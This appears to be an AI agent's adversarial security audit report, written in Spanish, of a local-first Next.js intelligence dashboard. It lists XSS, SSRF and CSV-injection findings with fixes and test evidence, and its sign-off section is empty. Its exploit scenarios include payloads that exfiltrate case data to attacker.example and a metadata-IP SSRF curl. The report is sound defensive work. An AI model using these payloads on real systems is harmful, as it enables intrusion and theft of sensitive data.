# ADVERSARIAL SECURITY AUDIT REPORT

- **Audit Status:** `APPROVED (0 CRITICAL / 0 HIGH OPEN OR UNVERIFIED)`
- **Auditor Agent:** `@redteam-auditor`
- **Target:** `c53c7d6` + working tree de Fase 8 (2026-12-04, árbol sin commit). La auditoría refleja el árbol tal como estaba a las **15:46 CET**; el workspace fue editado por otro agente durante la revisión y se re-verificaron todos los cambios posteriores (`safe-url`, rutas legacy, fronteras same-origin, `flights`, `health`, `report.ts`).
- **Scope:** repositorio completo (`src/`, `tests/`, `proxy.ts`, configuración, dependencias, Docker, CI, docs de seguridad) y runtime en `127.0.0.1:3310` con `DATA_DIR` temporal.
- **Método:** revisión manual adversaria + ejecución real (audit, typecheck, lint, **128 tests / 21 archivos**, build, servidor de producción, sondas HTTP) + harnesses transitorios (SSRF/degradación/CSV/R2) eliminados tras su ejecución. **No se modificó código de producción ni tests existentes.**
- **Summary Counts:**
  - `CRITICAL`: **0**
  - `HIGH`: **4** (`4 VERIFIED`, `0 OPEN`, `0 UNVERIFIED`) — **bloqueantes: 0**
  - `MEDIUM`: **11** (`9 VERIFIED/MITIGATED`, `1 FIXED — REVIEWED`, `1 OPEN` aceptado por diseño — VULN-012)
  - `LOW`: **4** (`3 VERIFIED`, `1 FIXED — REVIEWED`; `0 OPEN`)

> **EXIT GATE RULE:** el release no se firma con ningún `CRITICAL` o `HIGH` en estado `OPEN` **o sin verificación ejecutada**. Los `MEDIUM`/`LOW` abiertos se listan como riesgo residual no bloqueante con su tarea de hardening.

---

## 1. ATTACK SURFACE & THREAT MODEL

- **External Entry Points:**
  - **33 Route Handlers**:
    - Legacy (22): `acled`, `alerts`, `alerts/stream`, `conflicts`, `crypto`, `drones`, `earthquakes`, `export`, `fires`, `flights`, `gdelt`, `health`, `history`, `markets`, `news`, `notams`, `oil`, `polymarket`, `regional-alerts`, `ships`, `strikes`, `telegram`.
    - Intel (8): `intel/status`, `intel/sources`, `intel/records`, `intel/feed`, `intel/alerts`, `intel/graph`, `intel/provenance/:id`, `intel/analyze`.
    - Cases (3): `cases`, `cases/:id`, `cases/:id/export`.
  - Páginas HTML: `/`, `/replay`, `/intelligence` (workbench).
  - SSE: `/api/alerts/stream`.
  - WebSocket saliente opcional: `wss://stream.aisstream.io` (solo con `AISSTREAM_API_KEY`).
  - Frontera de despliegue: `next start` / contenedor standalone; por defecto loopback (`docker-compose` bindea `127.0.0.1:3000`).
- **Authentication Mechanism:** ninguna. Modelo local-first de un solo operador. La seguridad de red depende de no exponer el puerto o de un reverse proxy con TLS + auth (no incluido).
- **Sensitive Data Assets:**
  - Evidencia/casos en `DATA_DIR` (contexto sensible).
  - Claves opcionales: `AISSTREAM_API_KEY`, `ACLED_API_KEY/EMAIL`, `FAA_NOTAM_CLIENT_ID/SECRET`, `AI_API_KEY`, `OLLAMA_*`.
  - Auditoría IA (`ai-audit-YYYYMM.jsonl`): hash de pregunta y hash de salida, sin texto crudo de la respuesta.
  - No hay PII de usuarios, contraseñas ni sesiones.
- **Trust Boundaries:**
  1. Internet → servidor: **no confiable**; allowlist anti-SSRF, Zod, límite de cuerpo, escape contextual, timeouts.
  2. Navegador → API: mismo origen; sin auth; `proxy.ts` rechaza escrituras cross-origin (`Origin`/`X-Forwarded-Host` si `TRUST_PROXY=1`).
  3. Servidor → `DATA_DIR`: confianza local; append-only, dedupe por `contentHash`; **sin hash chain**.
  4. Servidor → LLM local: loopback por defecto (`AI_ALLOW_REMOTE=1` para opt-in); salida validada, sin tools, sin escritura en el store.
  5. Reverse proxy → app: confiable solo con `TRUST_PROXY=1`.
- **Actores y peor caso:** fuente upstream comprometida (XSS/desinformación/DoS), atacante de red si el puerto se expone, insider con acceso a disco, modelo IA alucinando. Peor caso: inyección de evidencia/XSS que lleve a una decisión operativa incorrecta o exfiltración de casos.
- **Cambios de superficie respecto a la auditoría anterior:** se eliminaron las fuentes tipográficas de Google; `fires`/`earthquakes`/`gdelt` ahora devuelven `503` en fallo; se añadieron `tests/leaflet-sinks.test.ts` y `tests/sse-cleanup.test.ts`; el CSRF considera `X-Forwarded-Host` solo con proxy de confianza.

---

## 2. MANDATORY APPSEC VERIFICATION CHECKLIST

### 2.1 Injection & Input Validation
- [x] **SQLi/NoSQLi/Command Injection:** N/A — no hay DB ni `child_process`; no hay `eval()`/`new Function()` con input.
- [x] **XSS en sumideros HTML de Leaflet:** `esc()` aplicado en todos los `bindPopup`/`bindTooltip`/`divIcon({html})` de `ConflictMap.tsx` y `replay/page.tsx`; `tests/leaflet-sinks.test.ts` recorre los campos externos y falla si aparecen sin `esc()`; `tests/escape.test.ts` cubre el escapador y el parser de Telegram. **VERIFIED.**
- [x] **XSS en React:** sin `dangerouslySetInnerHTML` ni `innerHTML =` en el render; React escapa texto. **VERIFIED.**
- [x] **XSS por esquema de URL:** `safeHttpUrl()` (`src/lib/security/safe-url.ts`) aplicado en `/api/news`, `/api/strikes` y `/api/regional-alerts`; `javascript:`/`data:`/`file:` se rechazan y el `href` queda vacío. **VERIFIED** (harness R2).
- [x] **Path traversal en casos:** `CaseIdSchema` (UUID) antes de tocar el filesystem; nombres de archivo generados por fecha, nunca por el id. **VERIFIED** (`tests/intel-api.test.ts`, `tests/cases-api.test.ts`, runtime `400`).
- [x] **Validación de entrada:** `analyze` y `cases` usan Zod `.strict()`; `records`/`graph` acotan `q` (≤200), `kind`, `sourceId` y `hours`; las rutas legacy validan `conflict`/`format`/`type`. **VERIFIED** (runtime `400`).
- [x] **ReDoS:** regex acotadas; sin patrones anidados sobre input no acotado; `q` y títulos tienen longitud máxima. **Review.**

### 2.2 Authentication, Sessions & Access Control
- [x] Cookies/sesiones/contraseñas: **N/A** (no hay auth).
- [x] **IDOR:** los casos se direccionan por UUID aleatorio; en modo local todo el que alcanza la API ve todo por diseño. **N/A local.**
- [x] **Exposición de red:** `docker-compose.yml` bindea `127.0.0.1:3000:3000`; `SECURITY.md`, README, RUNBOOK y DEPLOYMENT advierten que no debe exponerse sin proxy TLS + auth. Riesgo residual `MEDIUM` de despliegue (VULN-014), no `HIGH` por estar mitigado y documentado.
- [x] **Rate limit:** por ruta, `MAX_BUCKETS=5000`, `XFF` solo con `TRUST_PROXY=1`, `429` + `Retry-After`. **VERIFIED** (runtime: 10×400 → 429; `Retry-After: 54`).

### 2.3 Secrets, Configuration & HTTP Hardening
- [x] **Secretos:** sin claves hardcodeadas ni patrones `user:pass@`; solo `process.env`; `.env*` en `.gitignore`; `.env.example` con placeholders. **VERIFIED** (`grep`).
- [x] **CORS:** no se emite `Access-Control-Allow-Origin`; same-origin; CSRF por `Origin`. **VERIFIED** (runtime `403` cross-origin, `201` same-origin).
- [x] **Cabeceras:** CSP con nonce + `strict-dynamic`, `object-src 'none'`, `frame-ancestors 'none'`, `X-Frame-Options: DENY`, `nosniff`, `Referrer-Policy`, `Permissions-Policy`, COOP/CORP, HSTS solo producción no-loopback. **VERIFIED** (runtime).
- [x] **Errores:** las rutas devuelven JSON controlado; no se observaron stack traces en respuestas. No hay envelope uniforme con `request_id` (deuda de observabilidad, no vulnerabilidad).
- [x] **Supply chain:** `npm audit` = 0 (full y `--omit=dev`); lockfile v3 (560 paquetes).

### 2.4 SSRF, File Handling & Dependencies
- [x] **Allowlist SSRF:** HTTPS, puerto 443, sin credenciales, hosts derivados de configuración, bloqueo de loopback/privadas/link-local/CGNAT/ULA, revalidación tras redirect, límite de cuerpo. **VERIFIED** (suite + harness transitorio: 28 vectores + redirect + stream cap).
- [x] **`/api/export`:** base interna fija (`INTERNAL_BASE_URL` o `127.0.0.1:$PORT`), nunca `Host`/`url.origin`. **VERIFIED** (runtime con `Host: 169.254.169.254` → mismo GeoJSON v2).
- [x] **`/api/health`:** cada sonda constante se valida con `checkUpstreamUrl()` antes del fetch; sin input de usuario. **VERIFIED** (harness R2: 12 sondas, ninguna `blocked_by_upstream_policy`). Residual `LOW`: redirect/cuerpo no revalidados.
- [x] **Cuerpos upstream:** `readTextWithLimit` con `Content-Length` + stream + abort; 8 MiB default, 64 MiB FIRMS, 2 MiB Telegram/caché. **VERIFIED** (test + harness chunked).
- [x] **Uploads:** N/A (no hay subida de archivos).
- [x] **Dependencias:** 0 vulnerabilidades en `npm audit` (prod y full).

---

## 3. VULNERABILITY FINDINGS LOG

### [VULN-001] XSS almacenado/reflejado en sumideros HTML de Leaflet
- **Severity:** `HIGH`
- **Category:** Cross-Site Scripting (CWE-79)
- **Location:** `src/components/map/ConflictMap.tsx` (popups/tooltips/`divIcon`), `src/app/replay/page.tsx:128`, `src/components/map/strike-position.ts:49-50`, `src/lib/escapeHtml.ts`.
- **Status:** `VERIFIED`
- **Detalle:** todos los campos externos (`city.*`, `s.*`, `f.*`, `ship.*`, `d.*`, `e.*`, `alert.*`, `event.*`, `geo.place`, `layer.label`) se interpolan con `esc()`; `d.color` también está envuelto en `esc()`. Las únicas interpolaciones sin `esc()` son valores numéricos o constantes de configuración (`f.heading`, `d.heading`, `typeColor`, `color` de `flightColors`).
- **Exploit Scenario (PoC):** feed/Telegram con `<img src=x onerror="fetch('/api/cases').then(r=>r.text()).then(t=>fetch('https://attacker.example',{method:'POST',body:t}))">`; sin escapar, el popup ejecutaría el script en el origen de la app.
- **Required Remediation:** mantener `esc()` en cada sumidero; conservar el test estático como gate de PR.
- **Verification Proof:** `tests/leaflet-sinks.test.ts` (recorre ambos ficheros y falla ante `${campo}` sin `esc()`) + `tests/escape.test.ts` PASS en la suite **128/21**; revisión manual de todos los `bindPopup`/`bindTooltip`/`divIcon`. **VERIFIED.**

### [VULN-002] SSRF en `/api/export` vía Host header
- **Severity:** `HIGH`
- **Category:** Server-Side Request Forgery (CWE-918)
- **Location:** `src/app/api/export/route.ts:24-34`.
- **Status:** `VERIFIED`
- **Detalle:** `internalBase = INTERNAL_BASE_URL ?? http://127.0.0.1:${PORT}`; el `Host` del cliente no se usa. Persiste un self-fetch a loopback (no SSRF externo).
- **Exploit Scenario (histórico):** `curl -H 'Host: 169.254.169.254' /api/export` forzaba al servidor a contactar el destino interno.
- **Required Remediation:** mantener la base fija; opcionalmente componer internamente sin HTTP.
- **Verification Proof:** runtime `GET /api/export?conflict=iran-israel&format=geojson` → `200`, `schemaVersion: 2`, `features: 14`; con `Host: 169.254.169.254` → idéntico `schemaVersion: 2`, `conflict: iran-israel`. **VERIFIED.**

### [VULN-003] Fetch upstream sin allowlist, bloqueo de IP privadas ni límite de tamaño
- **Severity:** `HIGH`
- **Category:** SSRF / Resource Exhaustion (CWE-918, CWE-400)
- **Location:** `src/lib/security/upstream-policy.ts:89-104`, `src/lib/upstream.ts:63-132`, `src/lib/fetcher.ts:41-82`.
- **Status:** `VERIFIED`
- **Detalle:** `checkUpstreamUrl()` exige HTTPS, puerto 443, sin credenciales, host en allowlist y bloquea `localhost`, `*.local`, `0.0.0.0`, `10/8`, `127/8`, `169.254/16`, `172.16/12`, `192.168/16`, `100.64/10`, multicast, `::1`, `fc00::/7`, `fe80::/10` y `::ffff:*`. `fetchUpstream` revalida `res.url` tras redirect y `readTextWithLimit` corta el cuerpo.
- **Riesgo residual:** la allowlist se deriva de configuración; un feed mal configurado podría añadir un host. Revisar en cada PR (el test recorre todas las feeds configuradas).
- **Verification Proof:** `tests/security-policy.test.ts` (allowlist/privadas/puertos/credenciales/feeds) + harness transitorio **6/6 PASS** (28 vectores, hosts permitidos, todas las feeds, redirect a host no permitido → excepción, stream chunked > cap → excepción). **VERIFIED.**

### [VULN-004] Ausencia de CSP y cabeceras de seguridad
- **Severity:** `HIGH`
- **Category:** Security Misconfiguration (CWE-693)
- **Location:** `src/proxy.ts:60-105`; `next.config.ts` (`poweredByHeader:false`).
- **Status:** `VERIFIED`
- **Detalle:** CSP con nonce por petición y `strict-dynamic` (sin `unsafe-inline`/`unsafe-eval` en producción), `object-src 'none'`, `frame-ancestors 'none'`, `nosniff`, `DENY`, `Referrer-Policy`, `Permissions-Policy`, COOP/CORP, HSTS solo producción no-loopback. `font-src 'self' data:` (sin Google).
- **Concesiones:** `style-src 'unsafe-inline'` por Leaflet y `img-src https:` por teselas/fuentes; documentadas en ADR-006. `img-src https:` permite píxeles de tracking si existiera una inyección HTML (mitigado por `esc()`).
- **Verification Proof:** `tests/security-headers.test.ts` PASS; runtime: CSP con nonce, XFO `DENY`, `nosniff`, Referrer/Permissions/COOP/CORP presentes, sin `X-Powered-By`; HSTS `max-age=63072000; includeSubDomains` solo con `Host: intel.example.com`, ausente en loopback. **VERIFIED.**

### [VULN-005] Rate limit spoofeable y memoria no acotada
- **Severity:** `MEDIUM`
- **Category:** Abuse of Functionality / DoS (CWE-770)
- **Location:** `src/proxy.ts:19-58,136-177`.
- **Status:** `VERIFIED`
- **Detalle:** límites por ruta (Telegram 20, health/analyze 10, export 20, intel/cases 120, API 180), ventana 60 s, `MAX_BUCKETS=5000` con prune, XFF solo con `TRUST_PROXY=1`, `429` + `Retry-After`/`X-RateLimit-*`.
- **Riesgo residual:** limitador en memoria por proceso; en despliegue distribuido requiere store compartido (documentado).
- **Verification Proof:** `tests/security-headers.test.ts` (429 + XFF spoofing) PASS; runtime `POST /api/intel/analyze` ×12 → `400`×10 y `429` con `Retry-After: 54`, `X-RateLimit-Limit: 10`. **VERIFIED.**

### [VULN-006] Degradación silenciosa: HTTP 200 con colecciones vacías (fires/USGS/GDELT)
- **Severity:** `MEDIUM`
- **Category:** Improper Error Handling / Data Integrity (CWE-391)
- **Location:** `src/app/api/fires/route.ts:98-110`, `src/app/api/earthquakes/route.ts:56-61`, `src/app/api/gdelt/route.ts:49-54`.
- **Status:** `VERIFIED` (corregido en el árbol actual)
- **Detalle:** las tres rutas devuelven ahora `503` con `status: 'degraded'` y un `error` explícito en el `catch`; ya no devuelven `200` vacío.
- **Exploit Scenario (histórico):** al cortar la red, la UI mostraba “0 sismos/0 eventos” como calma.
- **Required Remediation:** mantener el patrón `503`/`degraded`; propagar `STALE` a la UI.
- **Verification Proof:** harness transitorio con `fetch` simulado caído: `fires`→503 `firms_unavailable`, `earthquakes`→503 `degraded`, `gdelt`→503 `degraded` (3/3 PASS). La clase residual en rutas agregadoras se sigue en **VULN-019**. **VERIFIED.**

### [VULN-007] Sin límite de tamaño en respuestas upstream
- **Severity:** `MEDIUM`
- **Category:** Resource Exhaustion (CWE-400)
- **Location:** `src/lib/fetcher.ts:41-82`, `src/lib/upstream.ts:27-30,70`.
- **Status:** `VERIFIED`
- **Detalle:** `Content-Length` + lectura por stream + abort; 8 MiB default, 64 MiB FIRMS (tope duro), 2 MiB caché stale, 2 MiB Telegram, 256 KiB traducción.
- **Verification Proof:** `tests/escape.test.ts` (declared cap) + harness chunked sin `Content-Length` (5 KB con cap 100 → `exceeded`). **VERIFIED.**

### [VULN-008] Telegram sin límites de concurrencia/tiempo/tamaño
- **Severity:** `MEDIUM`
- **Category:** Resource Exhaustion / ToS Abuse (CWE-770)
- **Location:** `src/app/api/telegram/route.ts:44-54,70-134,192-216`.
- **Status:** `FIXED — REVIEWED` (sin test dedicado; no bloqueante)
- **Detalle:** `MAX_CONCURRENCY=4`, `EMBED_TIMEOUT_MS=3000`, `EMBED_MAX_BYTES=2 MiB`, `MAX_TEXT_CHARS=2000`, caché LRU 5000, una discovery in-flight por canal, `8` probes acotados, redirect revalidado con `checkUpstreamUrl`.
- **Verification Proof:** revisión de código + runtime SSE/Telegram sin errores; pendiente test de concurrencia. **No bloqueante.**

### [VULN-009] SSE: fuga de timer / enqueue tras cierre
- **Severity:** `MEDIUM`
- **Category:** Resource Leak / Race Condition (CWE-772, CWE-362)
- **Location:** `src/app/api/alerts/stream/route.ts:19-90`.
- **Status:** `VERIFIED`
- **Detalle:** flag `closed`, `cleanup()` de los tres timers, `send()` con try/catch, heartbeat 20 s, cierre duro 30 min, listener `abort` con `removeEventListener`, `controller.close()` idempotente.
- **Verification Proof:** `tests/sse-cleanup.test.ts` (primer evento + cierre al abortar) PASS en la suite **128/21**; runtime `curl -N /api/alerts/stream?conflict=taiwan-china` → `data: {...}`. **VERIFIED.**

### [VULN-010] AIS: reconexión fija sin backoff máximo
- **Severity:** `LOW`
- **Category:** Availability / Resource Leak (CWE-400)
- **Location:** `src/lib/ais.ts:134-153`.
- **Status:** `FIXED — REVIEWED`
- **Detalle:** `reconnectDelayMs(attempt)` = exponencial con jitter, techo 60 s y `attempt` acotado; un solo `reconnectTimer`; reset al abrir; guarda contra sockets duplicados; frames >1 MB ignorados; mapas acotados.
- **Verification Proof:** revisión de código; pendiente test unitario de backoff (no bloqueante).

### [VULN-011] Coordenadas de strikes inventadas por jitter
- **Severity:** `MEDIUM`
- **Category:** Data Integrity / Misinformation (CWE-345)
- **Location:** `src/components/map/strike-position.ts:20-51`; `ConflictMap.tsx:955-991`.
- **Status:** `VERIFIED`
- **Detalle:** `geocodeStrike` usa `strikeLocations` configurados, exige palabra de ataque y no llama `Math.random`; `addStrikeMarker` etiqueta “Approximate place reference”.
- **Verification Proof:** `tests/strike-position.test.ts` (incluye `Math.random` que lanza) PASS. **VERIFIED.**

### [VULN-012] Ausencia de tamper-evidence y control de concurrencia en evidencia/casos
- **Severity:** `MEDIUM`
- **Category:** Insufficient Auditability (CWE-345)
- **Location:** `src/lib/intel/store.ts`, `src/lib/intel/cases.ts`.
- **Status:** `OPEN — ACCEPTED BY DESIGN` (no bloqueante; requiere aceptación del operador)
- **Detalle:** `IntelRecord` tiene provenance y `contentHash` (dedupe, no integridad); el store y los casos son append-only. **No hay hash chain, `record_hash`, verificación de archivo ni `409` de versión/`If-Match`.** El `history` va embebido en los snapshots de caso.
- **Exploit Scenario (PoC):** un insider edita una línea de `intel-YYYYMMDD.jsonl`; el replay la muestra como verdad sin detección.
- **Required Remediation:** decidir hash chain compatible (ADR-002) o aceptar el riesgo con backups/permisos; añadir control optimista de casos (`If-Match`/`revision` → `409`) y auditoría separada. **No afirmar que ya existe.**
- **Verification Proof:** confirmado por código; RUNBOOK §4.4 documenta que no hay hash chain. No bloqueante para el gate CRITICAL/HIGH.

### [VULN-013] Fuente tipográfica externa sin control de privacidad
- **Severity:** `LOW`
- **Category:** Privacy / Supply Chain (CWE-829)
- **Location:** `src/app/layout.tsx`, CSP `font-src`.
- **Status:** `VERIFIED` (corregido)
- **Detalle:** se eliminó `fonts.googleapis.com`; `font-src 'self' data:`; el layout no carga `<link>` externo. Persisten dependencias externas de teselas (`basemaps.cartocdn.com`, imágenes) y traducción (`translate.googleapis.com`, texto enviado), documentadas en THREAT_MODEL/RUNBOOK.
- **Verification Proof:** `grep -rn "fonts.googleapis.com\|fonts.gstatic.com" src` → exit 1 (sin resultados); CSP runtime `font-src 'self' data:`. **VERIFIED.**

### [VULN-014] Sin autenticación: exposición en red no protegida
- **Severity:** `MEDIUM`
- **Category:** Broken Access Control / Deployment Misconfiguration (CWE-306)
- **Location:** `src/app/api/**`, `Dockerfile`, `docker-compose.yml:9`, `SECURITY.md`, `docs/operations/RUNBOOK.md`.
- **Status:** `MITIGATED — VERIFIED` (riesgo residual de despliegue)
- **Detalle:** `docker-compose.yml` bindea `127.0.0.1:3000:3000`; `SECURITY.md`, README, RUNBOOK y DEPLOYMENT documentan que no debe exponerse sin proxy TLS + auth; el runtime de auditoría se arrancó en `127.0.0.1:3310`.
- **Exploit Scenario (PoC):** publicar el puerto en `0.0.0.0` sin proxy permite a cualquier host leer evidencia, crear/editar casos, consumir IA y exportar.
- **Required Remediation:** mantener el bind local; si se expone, reverse proxy con TLS + auth y `TRUST_PROXY=1` solo si sobrescribe XFF.
- **Verification Proof:** `grep -n "127.0.0.1" docker-compose.yml`; docs; runtime loopback. **Riesgo residual clasificado MEDIUM de despliegue, no HIGH, por estar mitigado y documentado.**

### [VULN-015] `/api/health` omite la allowlist anti-SSRF y sigue redirects
- **Severity:** `LOW`
- **Category:** SSRF / Defense in Depth (CWE-918)
- **Location:** `src/app/api/health/route.ts:5,26-40`.
- **Status:** `VERIFIED` (allowlist) — residual menor: redirect/cuerpo
- **Detalle:** las 12 sondas constantes se validan con `checkUpstreamUrl()` antes del fetch; si no pasan, devuelven `blocked_by_upstream_policy` y no se contacta el host. Todas las sondas actuales pasan la allowlist (incluida `feeds.bbci.co.uk`, que entra por las feeds configuradas). Las URLs son constantes (sin input de usuario).
- **Exploit Scenario (PoC):** un redirect desde un host sonda hacia loopback/metadata seguiría el fetch (SSRF ciego: no se lee el cuerpo, solo estado/latencia). Residual `LOW`, no bloqueante.
- **Required Remediation (residual):** revalidar `res.url` con `checkUpstreamUrl` y limitar el cuerpo.
- **Verification Proof:** harness R2: `GET /api/health` con `fetch` caído → `200`, 12 sondas y **ninguna** con `error:'blocked_by_upstream_policy'` (5/5 PASS); `checkUpstreamUrl` ya estaba cubierto por `tests/security-policy.test.ts`. **VERIFIED.**

### [VULN-016] CSV Formula Injection en exportación de casos
- **Severity:** `MEDIUM`
- **Category:** CSV Injection / Formula Injection (CWE-1236)
- **Location:** `src/lib/intel/report.ts:45-51` (`csvCell`), usado por `src/app/api/cases/[id]/export/route.ts:54-61`.
- **Status:** `FIXED — VERIFIED`
- **Detalle:** `csvCell` prefija `'` a los valores que empiezan por `=`, `+`, `-`, `@`, tab o CR antes de entrecomillar, neutralizando la evaluación como fórmula en Excel/LibreOffice. Aplica a todas las columnas (`evidence_id`, `source_id`, `title`, `source_url`, etc.).
- **Exploit Scenario (PoC):** un feed publica el título `=HYPERLINK("http://attacker.example/?x="&A1,"abrir")`; sin neutralizar, al abrir el CSV la celda se evalúa como fórmula.
- **Required Remediation:** mantener la neutralización y aplicar el mismo criterio a cualquier export tabular futuro.
- **Verification Proof:** `tests/intel.test.ts` — `neutraliza inyección de fórmulas en CSV` PASS en la suite **128/21**; harness R2: `reportToCsv` con `=HYPERLINK(...)` produce `'=HYPERLINK(...)` y no contiene `,=HYPERLINK(` (5/5 PASS). **VERIFIED.**

### [VULN-017] `href` sin sanear con URLs de feeds legacy (`javascript:`/`data:`)
- **Severity:** `MEDIUM`
- **Category:** Cross-Site Scripting / URL Scheme Injection (CWE-79, CWE-601)
- **Location:** `src/lib/security/safe-url.ts` (nuevo), `src/app/api/news/route.ts:65`, `src/app/api/strikes/route.ts:63`, `src/app/api/regional-alerts/route.ts:76`; consumidores `NewsFeed.tsx:33`, `StrikesPanel.tsx:86`, `RegionalAlertsPanel.tsx:144`.
- **Status:** `FIXED — VERIFIED`
- **Detalle:** `safeHttpUrl()` solo admite `http:`/`https:` absolutas (rechaza `javascript:`, `data:`, `file:`); `normalize.ts` lo reexporta. Las tres rutas legacy aplican `safeHttpUrl(link) ?? ''` antes de devolver el `link`/`url`, por lo que el cliente nunca recibe un esquema peligroso.
- **Exploit Scenario (PoC):** un feed comprometido sirve `<link>javascript:fetch('/api/cases')...</link>`; antes llegaba al `href`, ahora se sustituye por cadena vacía (enlace inerte). CSP sigue como defensa en profundidad.
- **Required Remediation:** mantener el saneado en servidor para cualquier nuevo campo de URL.
- **Verification Proof:** harness R2: `safeHttpUrl('javascript:...')`, `data:`, `file:` → `null`; `http(s)` → URL válida (5/5 PASS). `grep -n "safeHttpUrl"` en las tres rutas confirma su uso; `grep -rn "raw.githubusercontent" src` → 0. **VERIFIED.**

### [VULN-018] Fetch de cliente a `raw.githubusercontent.com` fuera de la allowlist
- **Severity:** `LOW`
- **Category:** Supply Chain / Privacy (CWE-829)
- **Location:** `src/components/map/ConflictMap.tsx:357`; assets `public/geo/admin0-boundaries.geojson`.
- **Status:** `FIXED — VERIFIED`
- **Detalle:** el navegador ya no descarga fronteras de GitHub; carga `/geo/admin0-boundaries.geojson` same-origin (Natural Earth 1:50m, dominio público, ~760 KB). Se elimina la dependencia de una rama mutable y el fallo silencioso por `connect-src 'self'`.
- **Exploit Scenario (histórico):** una rama `master` mutable introducía dependencia de integridad/disponibilidad; la CSP bloqueaba el fetch y la capa no cargaba.
- **Required Remediation:** mantener el asset versionado y revisar su licencia/atribución al actualizarlo.
- **Verification Proof:** `grep -rn "raw.githubusercontent" src` → exit 1 (0 coincidencias); `fetch('/geo/admin0-boundaries.geojson')`; asset presente y servido por Next (`public/`). **VERIFIED.**

### [VULN-019] Rutas agregadoras enmascaran el fallo total como `200` vacío (rutas cerradas; residual `telegram`)
- **Severity:** `MEDIUM`
- **Category:** Improper Error Handling / Data Integrity (CWE-391)
- **Location:** `src/lib/alertProviders.ts:36-90` (alertas), `src/app/api/news/route.ts:99-107`, `src/app/api/conflicts/route.ts:71-73`, `src/app/api/strikes/route.ts:81-83`, `src/app/api/regional-alerts/route.ts:103-106`, `src/app/api/flights/route.ts:35-38`, `src/app/api/telegram/route.ts:188-216`.
- **Status:** `FIXED — VERIFIED` (residual `telegram`)
- **Detalle:** `flights` (ambas fuentes rechazan), `news` (ninguna feed respondió), `conflicts`/`strikes` (todas las queries rechazadas) y `regional-alerts` (todos los países rechazados) devuelven `503 {status:'degraded', error:'*_unavailable'}`. `buildAlertsResponse` añade `dataStatus: 'OK' | 'DEGRADED' | 'NOT_APPLICABLE'`; si el proveedor falla devuelve `status:'CLEAR'` pero `dataStatus:'DEGRADED'`, y `AlertsPanel` muestra **“SOURCE DEGRADED / ALERT STATE UNKNOWN”** y “La ausencia de datos NO significa calma” (contrato explícito, no silencioso). **Residual real:** `telegram` sigue devolviendo `200 {posts:[]}` si todos los embeds fallan; es una fuente complementaria, no el estado de alertas.
- **Exploit Scenario (PoC):** con `global.fetch` caído, `/api/news`, `/api/conflicts`, `/api/strikes` y `/api/flights` → 503; `/api/alerts` → `200 {status:'CLEAR', dataStatus:'DEGRADED'}` (la UI lo etiqueta como desconocido); `/api/telegram` → `200 {posts:[]}` (residual).
- **Required Remediation (residual):** para `telegram`, añadir `status:'degraded'` si todos los canales fallan. Opcional: elevar `status` de alertas a `DEGRADED` cuando `dataStatus==='DEGRADED'` (hoy se compensa en la UI).
- **Verification Proof:** `tests/degraded-routes.test.ts` — 7 rutas (news/conflicts/strikes/flights/fires/earthquakes/gdelt) con `fetchUpstream` caído → `503 degraded`, **7/7 PASS**; `tests/upstream-stale.test.ts` (stale con `x-ironsight-stale:1`) PASS; harness R2: `flights`→503, `alerts`→200 `{status:'CLEAR',dataStatus:'DEGRADED'}`, `news`/`conflicts`→503; `tests/sse-cleanup.test.ts` PASS. Suite **128/21**. **FIXED — VERIFIED con residual `telegram`.**

---

## 4. AUTOMATED SECURITY TOOLING LOG

> Herramientas invocadas con `node node_modules/...` porque `node_modules/.bin` no contiene symlinks en este workspace. `PATH=/tmp/opencode/node/bin`.

| Tool / Command | Scope | Exit Code | Findings Summary |
| :--- | :--- | :--- | :--- |
| `npm audit --json` | Dependencias (full) | `0` | 0 vuln (info/low/moderate/high/critical = 0). Lockfile v3, 560 paquetes. |
| `npm audit --omit=dev --json` | Dependencias (prod) | `0` | 0 vuln altas/críticas. |
| `node node_modules/typescript/bin/tsc --noEmit` | TypeScript estricto | `0` | Sin errores. |
| `node node_modules/eslint/bin/eslint.js` | ESLint 9 + Next | `0` | 0 errores; 15 warnings (`react-hooks/exhaustive-deps`, `no-unused-expressions`). |
| `node node_modules/vitest/vitest.mjs run` | Vitest | `0` | **128 tests / 21 archivos PASS** (incluye `leaflet-sinks`, `sse-cleanup`, `degraded-routes` 7/7, `upstream-stale`, `security-policy`, `security-headers`, `cases-api`, `ai-guard`, CSV formula injection en `intel.test.ts`). |
| `node node_modules/next/dist/bin/next build` | Next build producción | `0` | Build correcto (re-ejecutado con el servidor parado; el primer intento con el servidor vivo falló por carrera sobre `.next`, no por código). |
| Harness SSRF transitorio (Vitest) | `checkUpstreamUrl`/redirect/cap | `0` | 6/6 PASS: 28 vectores bloqueados, allowlist, todas las feeds, redirect no permitido, stream chunked. Eliminado tras ejecutar. |
| Harness degradado transitorio (Vitest) | Rutas en fallo de red | `0` | `fires`/`earthquakes`/`gdelt`/`drones`/`flights`/`news`/`conflicts`/`strikes`/`regional-alerts` → 503 `degraded`; `alerts` → `200 {status:'CLEAR', dataStatus:'DEGRADED'}`; `telegram` → `200 {posts:[]}` (residual). Eliminado tras ejecutar. |
| Harness CSV transitorio (Vitest) | `reportToCsv` | `0` | Título `=HYPERLINK(...)` → celda `'=HYPERLINK(...)` (neutralizado). Eliminado tras ejecutar. |
| Harness R2 transitorio (Vitest) | `safeHttpUrl`, CSV, `flights`, `health`, `alerts` | `0` | 5/5 PASS: `javascript:`/`data:`/`file:` → `null`; CSV neutralizado; `flights` caído → 503 `degraded`; 12 sondas de health sin bloqueo de allowlist; `alerts` → `CLEAR` (residual VULN-019). Eliminado tras ejecutar. |
| Runtime `next start` en `127.0.0.1:3310` + `curl` | Cabeceras/CSRF/rate limit/endpoints | `0` | CSP+nonce, XFO DENY, nosniff, Referrer, Permissions, COOP/CORP; HSTS solo host público; CSRF 403; casos 201/400/403/404/409; analyze 503 `no_local_model`; export v2; SSE; 429+Retry-After. |
| `grep -rniE "(api[_-]?key|secret|password|bearer|private[_-]?key|aws_|oauth)" src` | Secretos | `0` (23 matches) | Solo referencias a `process.env`/comentarios/nombres de variables; sin valores hardcodeados. |
| `grep -rnE "https?://[^ ]*:[^ ]*@" src` | Credenciales en URL | `1` | Sin coincidencias. |
| `grep -rn "fonts.googleapis.com\|fonts.gstatic.com" src` | Privacidad fuentes | `1` | Sin coincidencias (VULN-013 corregido). |
| `grep -rn "url.origin" src/app/api/export/route.ts` | SSRF Host | `1` | Sin `url.origin`; base interna fija. |
| `grep -rn "Math.random" src` | Integridad coordenadas | `0` (3) | Solo jitter de backoff en `upstream.ts`/`ais.ts`; no en geocodificación de strikes. |
| `gitleaks` / `pip-audit` / `bandit` | — | N/A | No aplican/instalados; no se alega ejecución. |

---

## 5. FINAL RELEASE SIGN-OFF

